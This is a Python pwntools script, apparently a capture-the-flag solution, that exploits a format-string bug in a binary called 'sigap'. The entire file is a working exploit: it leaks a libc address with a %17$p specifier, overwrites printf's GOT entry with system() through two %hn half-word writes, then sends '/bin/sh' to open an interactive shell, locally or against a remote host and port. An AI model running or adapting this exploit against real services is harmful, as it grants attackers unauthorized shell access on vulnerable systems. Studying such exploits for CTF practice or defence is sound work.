#!/usr/bin/env python3
"""
solve_easy.py — Format String exploit for OPTION B (looped binary).

Binary:  x86-64, Partial RELRO (GOT writable), No PIE, No canary, NX on.
Bug:     `printf(nama)` on user-controlled `nama` (fgets, max 63 bytes) in proses_input().
         Buffer (incl. our addresses) appears at stack argument positions 6+.

Binary is NOW A LOOP: main() calls proses_input() infinitely.
Leak:    %17$p  =  libc_base + 0x29f75  (inside __libc_start_main)
         => libc_base = leak - 0x29f75  (page-aligned).
Write:   printf@GOT (0x403388) -> system() via two %hn half-word writes.
Shell:   send "/bin/sh" as the next nama; printf(nama) then runs system("/bin/sh").

Fully automated: no manual numbers. Local by default; use --host/--port for remote.
"""

from pwn import *
import argparse
import re
import shutil
import sys
import os

context.arch = "amd64"

# ---------------------------------------------------------------------------
# Binaries / constants
# ---------------------------------------------------------------------------
BINARY = "./sigap"
LOCAL_LIBC = "/usr/lib/x86_64-linux-gnu/libc.so.6"

PRINTF_GOT = 0x403388    # printf@GOT  ->  hijack to system()

# %17$p leaks libc_base + 0x29f75 (verified stable, looped state same as single-shot)
LIBCOFF_LEAK17 = 0x29f75
LEAK_POS = 17


def prepare_libc():
    """Ensure a local copy of the libc used to compute symbol offsets."""
    dst = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                       os.path.basename(LOCAL_LIBC))
    if not os.path.exists(dst):
        shutil.copy(LOCAL_LIBC, dst)
        log.info(f"copied {LOCAL_LIBC} -> {dst}")
    else:
        if not os.path.exists(LOCAL_LIBC):
            log.warning(f"{LOCAL_LIBC} missing; using existing {dst}")
    return dst


def get_libc_offsets(libc_path):
    libc = ELF(libc_path)
    return {
        "system": libc.symbols["system"],
        "printf": libc.symbols["printf"],
        "binsh":  next(libc.search(b"/bin/sh")),
    }


def main():
    parser = argparse.ArgumentParser(description="sigap format-string exploit (OPTION B looped)")
    parser.add_argument("--remote", action="store_true", help="attack instead of local")
    parser.add_argument("--host", default="127.0.0.1", help="remote host (with --remote)")
    parser.add_argument("--port", type=int, default=1337, help="remote port (with --remote)")
    parser.add_argument("--libc", default=None, help="path to remote libc (default: local)")
    args = parser.parse_args()

    libc_path = prepare_libc() if args.libc is None else args.libc
    offs = get_libc_offsets(libc_path)

    if args.remote:
        io = remote(args.host, args.port)
        log.info(f"[+] target {args.host}:{args.port}")
    else:
        io = process(BINARY)
        log.info(f"[+] local process pid={io.pid}")

    try:
        # ---- Stage 1: leak libc via %17$p ----
        io.recvuntil(b"Nama pelapor: ")
        io.sendline(f"%{LEAK_POS}$p".encode())
        data = io.recvuntil(b"Nama pelapor: ", timeout=4)
        m = re.search(rb"0x[0-9a-f]{12,16}", data)
        if not m:
            raise RuntimeError("could not find leak output")
        leak = int(m.group(0), 16)
        libc_base = leak - LIBCOFF_LEAK17
        if libc_base & 0xFFF:
            raise RuntimeError(f"leak produced non-page-aligned base: {hex(libc_base)}")
        log.success(f"leak %{LEAK_POS}$p = {hex(leak)}  ->  libc_base = {hex(libc_base)}")

        # ---- Stage 2: printf@GOT -> system() (two %hn half-writes) ----
        system_addr = libc_base + offs["system"]
        log.success(f"system()  = {hex(system_addr)}")
        log.success(f"printf()  = {hex(libc_base + offs['printf'])}"
                    f"  /bin/sh = {hex(libc_base + offs['binsh'])}")

        # We are now at iteration 3's "Nama pelapor: " prompt
        # Send overwrite payload immediately (offset 6, addresses at start)
        writes = {
            PRINTF_GOT: p16(system_addr & 0xffff),
            PRINTF_GOT + 2: p16((system_addr >> 16) & 0xffff),
        }
        payload = fmtstr_payload(6, writes, write_size="short", numbwritten=0)
        if len(payload) >= 63:
            raise RuntimeError(f"stage-2 payload too long: {len(payload)} bytes (>62)")
        io.sendline(payload)

        # CRITICAL: After GOT overwrite, the NEXT printf("Nama pelapor: ") runs as system()
        # and prints error to stderr — NO PROMPT on stdout. Do NOT wait for it.
        # Just send "/bin/sh" now; it will be consumed by the FOLLOWING printf(nama).
        import time
        time.sleep(0.5)
        try:
            io.recv(timeout=1)  # drain the system("Nama pelapor: ") error output
        except EOFError:
            pass
        io.sendline(b"/bin/sh")
        log.success("sent /bin/sh — spawning shell...")
        io.interactive()

    except Exception as e:
        log.failure(f"exploit failed: {e}")
        try:
            io.close()
        except Exception:
            pass
        sys.exit(1)


if __name__ == "__main__":
    main()